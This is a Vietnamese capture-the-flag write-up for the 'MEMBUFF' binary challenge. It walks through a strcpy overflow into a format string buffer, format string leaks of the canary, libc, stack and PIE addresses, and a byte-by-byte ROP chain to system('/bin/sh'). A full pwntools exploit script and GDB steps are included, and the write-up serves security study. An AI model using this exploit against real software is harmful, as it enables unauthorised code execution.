# WRITEUP: MEMBUFF

## 1. Tổng quan challenge

Challenge sử dụng nhiều kỹ thuật Binary Exploitation kết hợp với nhau:

- Stack Overflow.
- Format String Vulnerability.
- Information Disclosure.
- Leak Canary.
- Leak libc.
- Leak Stack Address.
- Leak PIE Base.
- Stack Manipulation.
- ROP Chain.
- Ret2libc.

Điểm đặc biệt của challenge là vùng nhận input ban đầu không trực tiếp bị overflow khi `read()`, nhưng chương trình sử dụng `strcpy()` để copy dữ liệu sang một vùng nhớ nhỏ hơn.

Ngoài ra, chương trình còn có một lỗ hổng Format String, cho phép leak những thông tin quan trọng trên stack.

Ý tưởng khai thác tổng quát:

1. Tận dụng `strcpy()` để ghi đè vùng chứa format string.
2. Sử dụng Format String để leak Canary, libc, stack và PIE.
3. Tính toán các địa chỉ cần thiết.
4. Tận dụng khả năng ghi đè nhiều lần của chương trình để xây dựng ROP chain.
5. Vượt qua Canary và chuyển hướng luồng thực thi đến `system("/bin/sh")`.

---

# 2. Phân tích source code

## 2.1. Các biến local

Trong IDA, các biến được nhận diện như sau:

```c
int format;          // [rbp-0x128]
int choice;          // [rbp-0x124]
char input[200];     // [rbp-0x120]
char format_2[50];   // [rbp-0x58]
char copy_end[30];   // [rbp-0x26]
unsigned __int64 v9; // [rbp-0x8]
```

Đây là những biến quan trọng nhất của challenge.

Ta có thể hình dung stack frame:

```text
Địa chỉ cao
+--------------------------+
| Saved RIP                | rbp + 0x8
+--------------------------+
| Saved RBP                | rbp
+--------------------------+
| v9                       | rbp - 0x8
+--------------------------+
| Các vùng local khác      |
+--------------------------+
| copy_end[30]             | rbp - 0x26
+--------------------------+
| format_2[50]             | rbp - 0x58
+--------------------------+
| Các vùng local khác      |
+--------------------------+
| input[200]               | rbp - 0x120
+--------------------------+
| format                   | rbp - 0x128
+--------------------------+
Địa chỉ thấp
```

Điểm cần chú ý:

`format_2` và `copy_end` nằm gần nhau trên stack.

Khoảng cách giữa hai địa chỉ bắt đầu:

```python
0x58 - 0x26 = 0x32
```

Tức là:

```text
format_2 + 0x32 = copy_end
```

Đây chính là cơ sở để khai thác lỗi tràn dữ liệu từ `format_2` sang `copy_end`.

Lưu ý: Cần kiểm tra lại địa chỉ thực tế trong GDB vì compiler có thể bố trí thêm padding và các biến tạm.

## 2.2. Phân tích luồng chương trình

Chương trình có hai vòng lặp và cho phép người dùng lựa chọn các chức năng.

### Choice 1: Nhập dữ liệu

```c
if (choice == 1)
{
    memset(input, 0, 0xC7);

    printf("read: ");
    read(0, input, 0xC7);
}
```

Chương trình đọc tối đa:

```text
0xC7 = 199 bytes
```

Trong khi:

```c
char input[200];
```

Như vậy, bản thân thao tác `read()` không vượt quá kích thước input.

Tuy nhiên, vấn đề nằm ở bước copy tiếp theo.

### Choice 2: Copy dữ liệu

```c
else
{
    if (choice != 2)
        return 0;

    strcpy(format_2, input);
}
```

Ở đây:

```c
strcpy(format_2, input);
```

Ta có:

```text
input:     200 bytes
format_2:   50 bytes
```

Không có kiểm tra kích thước dữ liệu trước khi copy.

Do đó, nếu input dài hơn 50 byte, `strcpy()` sẽ ghi vượt khỏi `format_2`.

Đây là lỗ hổng Stack Buffer Overflow.

Đặc biệt, do `copy_end` nằm ngay phía trên `format_2` theo địa chỉ stack, dữ liệu có thể tiếp tục ghi đè lên `copy_end`.

### Choice 3: Chọn format và in dữ liệu

Chương trình có đoạn tương tự:

```c
if (format == 1)
{
    strcpy(copy_end, "{ \n \"buffer\": \"%s\" \n }\n");
}
else if (format == 2)
{
    strcpy(copy_end, "%s\n");
}
else
{
    puts("wrong format !");
}

puts("printing ...");
printf(copy_end, format_2);
```

Đây là phần quan trọng nhất.

Hàm:

```c
printf(copy_end, format_2);
```

có nghĩa:

- `copy_end` là format string.
- `format_2` là argument đầu tiên.

Nếu ta kiểm soát được nội dung của `copy_end`, ta có thể biến format string thành:

```c
printf("%p %p %p", format_2);
```

Khi đó, chương trình sẽ đọc các giá trị argument tương ứng.

Nếu format string chứa `%p`, ta có thể leak các địa chỉ trên stack.

Nếu chứa `%s`, có thể đọc dữ liệu tại địa chỉ được cung cấp làm argument, nếu địa chỉ hợp lệ và có thể truy cập.

Đây là Format String Vulnerability.

---

# 3. Hiểu cơ chế khai thác strcpy

Đây là phần quan trọng nhất của challenge.

Tính chất của `strcpy()`:

```c
strcpy(dest, src);
```

Có hai đặc điểm:

1. Copy dữ liệu cho đến khi gặp byte NULL `0x00`.
2. Sau khi copy xong, tự động ghi thêm một byte NULL ở cuối.

Ví dụ:

```text
Source:

41 41 41 41 41 00

Destination:

41 41 41 41 41 00
```

Trong challenge, ta lợi dụng việc `format_2` và `copy_end` nằm sát nhau.

Khoảng cách:

```text
copy_end - format_2 = 0x32
```

Do đó, nếu gửi:

```python
payload = b'A' * 0x32
```

Sau khi `strcpy()`:

```text
format_2:

AAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAAA

copy_end:

A...
```

Khi thêm format string vào sau 50 byte:

```python
payload = b'+' * 0x32
payload += b'%45$p'
```

Dữ liệu được copy sẽ có dạng:

```text
format_2:
+ + + + + ... + +

copy_end:
%45$p
```

Như vậy, ta đã đưa format string vào vùng `copy_end`.

Khi chương trình thực hiện:

```c
printf(copy_end, format_2);
```

Format String Vulnerability được kích hoạt.

Đây là kỹ thuật kết hợp Stack Overflow và Format String.

---

# 4. Debug stack bằng GDB/pwndbg

Không nên chỉ dựa vào offset của writeup.

Cần tự kiểm tra stack để biết dữ liệu nằm ở đâu.

## 4.1. Khởi động GDB

```bash
gdb ./chall_patched
```

Kiểm tra bảo vệ:

```gdb
checksec
```

Đặt breakpoint:

```gdb
b main
run
```

## 4.2. Quan sát thanh ghi

```gdb
info registers
```

Hai thanh ghi quan trọng:

```text
RBP
RSP
```

Trong đó:

- RBP: Base Pointer của stack frame hiện tại.
- RSP: Stack Pointer hiện tại.

Xem stack:

```gdb
stack 50
```

Hoặc:

```gdb
telescope $rsp 40
```

## 4.3. Xem các biến local

```gdb
p/x $rbp
```

Xem địa chỉ input:

```gdb
p/x $rbp-0x120
```

Xem format_2:

```gdb
p/x $rbp-0x58
```

Xem copy_end:

```gdb
p/x $rbp-0x26
```

Kiểm tra nội dung:

```gdb
x/200bx $rbp-0x120
x/50bx $rbp-0x58
x/30bx $rbp-0x26
```

Một số lệnh quan trọng:

| Lệnh | Chức năng |
|---|---|
| `stack 50` | Quan sát stack |
| `telescope $rsp 40` | Xem các địa chỉ từ RSP |
| `info registers` | Xem thanh ghi |
| `x/80gx $rsp` | Xem 80 QWORD |
| `x/200bx ADDRESS` | Xem từng byte |
| `x/s ADDRESS` | Xem chuỗi |
| `vmmap` | Xem các vùng memory mapping |
| `canary` | Tìm Canary |
| `disassemble main` | Xem assembly của main |
| `ni` | Thực thi một instruction |
| `si` | Thực thi và đi vào hàm |
| `finish` | Chạy đến khi hàm hiện tại kết thúc |

## 4.4. Debug read()

Đặt breakpoint:

```gdb
b read
```

Khi dừng tại read:

```gdb
info registers rdi rsi rdx
```

Theo AMD64 System V ABI:

```text
RDI = fd
RSI = buffer
RDX = số byte đọc
```

Xem buffer:

```gdb
x/200bx $rsi
```

Sau khi read hoàn thành:

```gdb
finish
```

Kiểm tra lại:

```gdb
x/200bx $rbp-0x120
```

Mục tiêu là xác nhận payload đã nằm đúng trong input.

## 4.5. Debug strcpy()

Đặt breakpoint:

```gdb
b strcpy
```

Khi dừng:

```gdb
info registers rdi rsi
```

Theo ABI:

```text
RDI = destination
RSI = source
```

Kiểm tra:

```gdb
x/100bx $rsi
x/100bx $rdi
```

Sau khi thực thi:

```gdb
finish
```

Kiểm tra vùng đích:

```gdb
x/100bx $rbp-0x58
```

Cần quan sát:

- Dữ liệu bắt đầu từ đâu?
- Khi nào nó vượt qua format_2?
- Nó có ghi đè copy_end không?
- Byte NULL được thêm vào vị trí nào?

Đây là cách xác nhận chính xác cơ chế overflow.

---

# 5. Tìm Format String Offset

Writeup sử dụng:

```python
load = b'+' * 0x32
load += b'%45$p%43$p%p%49$p'
```

Vấn đề cần giải quyết:

Tại sao lại là 45, 43 và 49?

Đây không phải những con số cố định của Format String.

Chúng phụ thuộc vào cách compiler bố trí stack và cách printf nhận argument.

## 5.1. Cách printf nhận argument trên AMD64

Với:

```c
printf(copy_end, format_2);
```

Ta có:

```text
RDI = copy_end
RSI = format_2
```

Đây là hai argument đầu tiên theo ABI.

Trong cơ chế variadic của printf:

```text
%1$p
```

tương ứng với argument đầu tiên sau format string.

Các argument tiếp theo được lấy từ những vị trí phù hợp trong register-save area và stack overflow area.

Vì vậy, không thể lấy trực tiếp một dòng trong `telescope` rồi kết luận đó là `%1$p`, `%2$p`.

## 5.2. Khảo sát các argument

Có thể thử:

```python
payload = b'+' * 0x32

payload += b'|'.join(
    f'%{i}$p'.encode()
    for i in range(1, 16)
)
```

Sau đó tăng dần phạm vi khảo sát.

Lưu ý: Payload phải nằm trong giới hạn input và cần tính đến việc `strcpy()` dừng ở NULL byte.

## 5.3. Nhận diện các địa chỉ

Các dạng địa chỉ thường gặp:

| Giá trị | Khả năng |
|---|---|
| `0x7f...` | libc hoặc shared library |
| `0x55...` | PIE binary |
| `0x7fff...` | Stack |
| Giá trị 64-bit có byte thấp bằng 00 | Có thể là Canary |
| `0x41414141` | Marker do người dùng nhập |

Không được kết luận chỉ dựa vào hình dạng địa chỉ.

Phải đối chiếu với GDB.

## 5.4. Xác định Canary

Trong GDB:

```gdb
canary
```

Hoặc kiểm tra vị trí Canary theo assembly.

Ví dụ nếu Canary được lưu tại `rbp-0x8`:

```gdb
x/gx $rbp-0x8
```

So sánh với giá trị leak từ Format String.

Canary x86-64 thông thường có byte thấp nhất bằng NULL:

```text
0x123456789abcde00
```

Nếu một argument trùng với giá trị GDB thì đã tìm đúng Canary.

## 5.5. Xác định libc leak

Dùng:

```gdb
vmmap
```

Để xác định vùng mapping của libc.

Sau đó:

```gdb
info symbol ADDRESS
```

Nếu địa chỉ leak thuộc libc, xác định offset:

```python
libc.address = libc_leak - offset
```

Offset phải tương ứng với chính xác địa chỉ được leak.

Ví dụ nếu leak một địa chỉ bên trong `__libc_start_call_main`, cần xác định displacement của địa chỉ đó so với libc base.

Không được mặc định mọi libc leak đều sử dụng `libc.sym['puts']`.

## 5.6. Xác định Stack leak

Địa chỉ stack thường có dạng:

```text
0x7ffffff...
```

Kiểm tra:

```gdb
vmmap
```

Sau đó:

```gdb
telescope STACK_ADDRESS 20
```

Mục tiêu là xác định địa chỉ đó đang trỏ đến:

- Biến local.
- Saved RBP.
- Saved RIP.
- Vùng stack khác.

Trong challenge này, stack leak được dùng để tính toán vị trí cần thiết khi xây dựng ROP chain.

## 5.7. Xác định PIE leak

Địa chỉ thuộc PIE binary thường có dạng:

```text
0x555555...
```

Kiểm tra:

```gdb
info symbol ADDRESS
```

Nếu địa chỉ leak là `main+offset`, có thể tính:

```python
exe.address = pie_leak - exe.sym['main']
```

Không nên mặc định địa chỉ leak luôn là main.

Phải xác định chính xác symbol hoặc instruction mà địa chỉ đó trỏ đến.

---

# 6. Leak thông tin bằng Format String

Payload của writeup:

```python
load = b'+' * 0x32
load += b'%45$p%43$p%p%49$p'
```

Sau khi chương trình thực hiện:

```c
printf(copy_end, format_2);
```

Ta nhận được các giá trị leak.

Writeup sử dụng cách phân tích:

```python
p.recvuntil(b'printing ... \n')

order = p.recvuntil(b'> ', drop=True).split(b'0x')

libc_leak = int(order[1], 16)
libc.address = libc_leak - 0x2a1ca

canary = int(order[2], 16)
stack_leak = int(order[3], 16)

binary = int(order[4], 16)
exe.address = binary - 0x11a9
```

Ý nghĩa:

| Biến | Ý nghĩa |
|---|---|
| `libc_leak` | Địa chỉ bên trong libc |
| `libc.address` | libc base |
| `canary` | Giá trị Stack Canary |
| `stack_leak` | Địa chỉ trên stack |
| `binary` | Địa chỉ thuộc PIE binary |
| `exe.address` | PIE base |

Lưu ý: Các offset `0x2a1ca` và `0x11a9` là offset tương ứng với binary/libc mà tác giả sử dụng.

Cần xác nhận chúng với file local và file challenge.

Ngoài ra, cách `split(b'0x')` khá phụ thuộc output. Khi viết exploit ổn định hơn, nên sử dụng `recvuntil`, `recvline` và tách các trường bằng delimiter rõ ràng.

---

# 7. Tính toán các địa chỉ phục vụ ROP

Sau khi leak được thông tin, ta tính toán các địa chỉ.

## 7.1. Tìm pop rdi

```python
pop_rdi = 0x10f75b + libc.address
```

Gadget:

```asm
pop rdi
ret
```

Dùng để đưa argument đầu tiên vào RDI.

## 7.2. Tìm /bin/sh

```python
shell_addr = next(libc.search(b'/bin/sh'))
```

Đây là địa chỉ chuỗi:

```text
/bin/sh
```

## 7.3. Tìm system

```python
system = libc.sym['system']
```

Khi gọi:

```c
system("/bin/sh");
```

Chương trình sẽ thực thi shell.

## 7.4. Tìm ret gadget

```python
ret = 0x142e + exe.address
```

Gadget `ret` có thể được sử dụng để căn chỉnh stack trước khi gọi system.

Cần kiểm tra gadget này thực sự tồn tại tại offset tương ứng.

---

# 8. Kỹ thuật ghi đè stack nhiều lần

Đây là phần khó nhất của challenge.

Do sử dụng `strcpy()`, ta không thể đơn giản gửi một ROP chain chứa các địa chỉ 64-bit liên tiếp.

Lý do:

Các địa chỉ libc thường có dạng:

```text
0x0000155555551234
```

Biểu diễn little-endian:

```text
34 12 55 55 55 15 00 00
```

Hai byte NULL cuối khiến `strcpy()` dừng copy.

Do đó, writeup tận dụng việc có thể ghi nhiều lần để hoàn thiện địa chỉ.

## 8.1. Ghi địa chỉ system

```python
load = flat(
    b'+' * 0x78,
    system
)

sl(b'1')
sa(b'read: ', load)

sla(b'> ', b'2')
```

Mục đích là ghi địa chỉ `system` vào vị trí ROP tương ứng.

## 8.2. Ghi địa chỉ /bin/sh

Lần đầu:

```python
load = flat(
    b'+' * 0x71,
    shell_addr
)
```

Lần tiếp theo:

```python
load = flat(
    b'+' * 0x70,
    shell_addr
)
```

Tại sao phải ghi hai lần?

Vì lần ghi đầu tiên và lần ghi thứ hai có điểm bắt đầu lệch nhau một byte.

Tác giả tận dụng byte NULL tự động được thêm vào bởi `strcpy()` để hoàn thiện địa chỉ.

## 8.3. Ghi pop rdi

```python
load = flat(
    b'+' * 0x69,
    pop_rdi
)
```

Sau đó:

```python
load = flat(
    b'+' * 0x68,
    pop_rdi
)
```

Mục tiêu là ghi đầy đủ địa chỉ gadget.

## 8.4. Ghi ret gadget

```python
load = flat(
    b'+' * 0x61,
    ret
)
```

Lần tiếp theo:

```python
load = flat(
    b'+' * 0x60,
    ret
)
```

Gadget ret được đặt vào vị trí cần thiết để hỗ trợ alignment.

## 8.5. Ghi RBP

```python
load = flat(
    b'+' * 0x59,
    stack_leak
)
```

Lần tiếp theo:

```python
load = flat(
    b'+' * 0x58,
    stack_leak
)
```

Mục đích là thiết lập lại RBP theo stack layout mà tác giả đã tính toán.

Không nên mặc định stack leak nào cũng dùng được làm RBP.

Cần kiểm tra quan hệ giữa RBP, RSP và các địa chỉ ROP bằng GDB.

## 8.6. Ghi Canary

Canary có byte thấp nhất bằng NULL.

Ví dụ:

```text
0x123456789abcde00
```

Khi sử dụng:

```python
canary >> 8
```

Ta loại bỏ byte NULL thấp nhất.

Payload:

```python
load = flat(
    b'+' * 0x51,
    canary >> 8
)
```

Sau đó ghi thêm:

```python
load = flat(
    b'+' * 0x50
)
```

Mục tiêu là hoàn thiện Canary bằng cách tận dụng NULL terminator.

Đây là lý do writeup không ghi nguyên Canary theo cách thông thường.

---

# 9. ROP Chain cuối cùng

Mục tiêu cuối cùng là xây dựng chuỗi thực thi tương đương:

```asm
pop rdi
ret

/bin/sh

system
```

Trong đó:

```text
RDI = địa chỉ "/bin/sh"
RIP = system
```

Khi chương trình thực hiện return, luồng thực thi được chuyển đến gadget và cuối cùng gọi:

```c
system("/bin/sh");
```

Cần kiểm tra stack alignment và thứ tự các giá trị tại thời điểm `leave; ret`.

---

# 10. Exploit script theo writeup gốc

Dưới đây là phiên bản giữ nguyên tư duy của tác giả:

```python
#!/usr/bin/env python3

from pwn import *

exe = ELF('./chall_patched', checksec=False)
libc = ELF('./libc.so.6', checksec=False)

context.binary = exe
context.log_level = 'debug'

# Leak
sla(b'> ', b'1')

load = b'+' * 0x32
load += b'%45$p%43$p%p%49$p'

sa(b'read: ', load)

sla(b'> ', b'2')
sla(b'> ', b'3')
sla(b'which format ? > ', b'0')

p.recvuntil(b'printing ... \n')

order = p.recvuntil(b'> ', drop=True).split(b'0x')

libc_leak = int(order[1], 16)
libc.address = libc_leak - 0x2a1ca

canary = int(order[2], 16)
stack_leak = int(order[3], 16)

binary = int(order[4], 16)
exe.address = binary - 0x11a9

# Calculate addresses
pop_rdi = libc.address + 0x10f75b
shell_addr = next(libc.search(b'/bin/sh'))
system = libc.sym['system']
ret = exe.address + 0x142e

# Write system
load = flat(
    b'+' * 0x78,
    system
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

# Write shell
load = flat(
    b'+' * 0x71,
    shell_addr
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

load = flat(
    b'+' * 0x70,
    shell_addr
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

# Write pop rdi
load = flat(
    b'+' * 0x69,
    pop_rdi
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

load = flat(
    b'+' * 0x68,
    pop_rdi
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

# Write ret
load = flat(
    b'+' * 0x61,
    ret
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

load = flat(
    b'+' * 0x60,
    ret
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

# Write RBP
load = flat(
    b'+' * 0x59,
    stack_leak
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

load = flat(
    b'+' * 0x58,
    stack_leak
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

# Restore Canary
load = flat(
    b'+' * 0x51,
    canary >> 8
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

load = flat(
    b'+' * 0x50
)

sl(b'1')
sa(b'read: ', load)
sla(b'> ', b'2')

p.interactive()
```

Lưu ý: Đây là bản tái hiện logic của writeup. Cần bổ sung phần khởi tạo `p` phù hợp với môi trường local/remote và xác nhận chính xác prompt, offset, libc trước khi chạy. Không nên coi các offset hardcode là dùng được cho binary khác.

---

# 11. Các lệnh GDB/pwndbg cần ghi nhớ

| Lệnh | Ý nghĩa |
|---|---|
| `checksec` | Kiểm tra cơ chế bảo vệ |
| `b main` | Breakpoint tại main |
| `b read` | Breakpoint tại read |
| `b strcpy` | Breakpoint tại strcpy |
| `b printf` | Breakpoint tại printf |
| `disassemble main` | Xem assembly main |
| `info registers` | Xem thanh ghi |
| `stack 50` | Xem stack |
| `telescope $rsp 40` | Quan sát stack từ RSP |
| `telescope $rbp-0x120 50` | Quan sát stack quanh biến local |
| `x/100bx ADDRESS` | Xem từng byte |
| `x/20gx ADDRESS` | Xem QWORD |
| `x/s ADDRESS` | Xem chuỗi |
| `canary` | Kiểm tra Canary |
| `vmmap` | Xem memory mapping |
| `vmmap ADDRESS` | Xác định vùng chứa địa chỉ |
| `search -s "/bin/sh"` | Tìm chuỗi trong memory |
| `rop` | Tìm và xem gadget |
| `ni` | Thực thi instruction |
| `si` | Step vào hàm |
| `finish` | Chạy đến khi hàm hiện tại kết thúc |

---

# 12. Dấu hiệu nhận biết các lỗ hổng tương tự

Khi gặp một challenge mới, cần chú ý những dấu hiệu sau:

## Stack Buffer Overflow

Tìm các hàm:

```c
strcpy()
strcat()
sprintf()
gets()
read()
memcpy()
```

Đặc biệt chú ý trường hợp:

```c
char small_buffer[50];
strcpy(small_buffer, large_input);
```

Đây là dấu hiệu rất rõ của Stack Overflow.

## Format String

Tìm các đoạn:

```c
printf(user_input);
```

Hoặc:

```c
printf(buffer);
```

Đây là lỗi Format String trực tiếp.

Ngoài ra, nếu thấy:

```c
printf(format_string, argument);
```

Hãy kiểm tra xem `format_string` có bị người dùng kiểm soát hay không.

## Information Disclosure

Tìm các hàm:

```c
printf("%p", value);
printf("%s", pointer);
puts(buffer);
```

Hoặc các format string có thể bị ghi đè.

## Canary

Nếu binary bật Canary và có stack overflow, cần tìm cách leak Canary hoặc giữ nguyên giá trị Canary.

## PIE

Nếu binary bật PIE, cần tìm một địa chỉ thuộc binary để tính PIE base.

## ASLR

Nếu ASLR bật, các địa chỉ libc và stack thay đổi giữa các lần chạy.

Do đó, cần leak địa chỉ trong mỗi tiến trình trước khi sử dụng chúng.

---

# 13. Tổng kết tư duy khai thác

Đây là sơ đồ toàn bộ quá trình giải challenge:

```text
                 SOURCE CODE
                      |
                      v
             Phân tích các biến local
                      |
                      v
             Phát hiện strcpy overflow
                      |
                      v
          format_2 nằm sát copy_end
                      |
                      v
        Ghi đè copy_end bằng format string
                      |
                      v
             printf(copy_end, format_2)
                      |
                      v
             Format String Leak
                      |
          +-----------+-----------+
          |           |           |
          v           v           v
        Canary      libc         Stack
          |           |           |
          |           v           |
          |        libc base      |
          |           |           |
          +-----------+-----------+
                      |
                      v
                 Leak PIE
                      |
                      v
               Tính các địa chỉ
                      |
                      v
              Ghi đè stack nhiều lần
                      |
                      v
                Khôi phục Canary
                      |
                      v
                  ROP Chain
                      |
                      v
              pop rdi; ret
                      |
                      v
                  /bin/sh
                      |
                      v
                   system
                      |
                      v
                    SHELL
```

## 14. Những kiến thức quan trọng nhất cần nhớ

1. **Stack Layout:** Phải biết các biến local nằm ở đâu và khoảng cách giữa chúng.

2. **strcpy Overflow:** Không giới hạn kích thước copy, có thể ghi vượt qua vùng đích.

3. **Null Terminator:** `strcpy()` dừng ở NULL và tự thêm NULL ở cuối chuỗi đã copy.

4. **Format String:** `%p` có thể leak các giá trị argument, `%s` có thể đọc dữ liệu tại địa chỉ hợp lệ.

5. **Positional Parameter:** `%43$p`, `%45$p`... phụ thuộc vào stack/register argument layout, không cố định giữa các binary.

6. **Canary:** Thường có byte thấp nhất bằng NULL trên Linux x86-64.

7. **libc Leak:** Phải xác định chính xác địa chỉ được leak thuộc symbol hay instruction nào mới tính đúng libc base.

8. **PIE Leak:** Lấy địa chỉ leak trừ offset tương ứng trong binary.

9. **Stack Leak:** Phải xác định quan hệ của địa chỉ leak với RBP/RSP trước khi dùng để xây dựng ROP.

10. **ROP Chain:** Cần sắp xếp đúng thứ tự gadget, argument, return address và kiểm tra alignment.

**Điều quan trọng nhất của challenge này không phải là nhớ các offset 0x78, 0x71, 0x70 hay các index `%43$p`, `%45$p`.**

Mà là hiểu cách tự tìm ra chúng:

- Dùng IDA để phân tích stack frame.
- Dùng GDB để xác nhận địa chỉ thực tế.
- Dùng Format String để khảo sát argument.
- Đối chiếu leak với memory mapping.
- Dùng GDB kiểm tra từng lần ghi đè.
- Cuối cùng xác nhận ROP chain trước khi return.

Khi hiểu được quy trình này, bạn có thể áp dụng lại tư duy cho những challenge Stack Overflow kết hợp Format String khác.
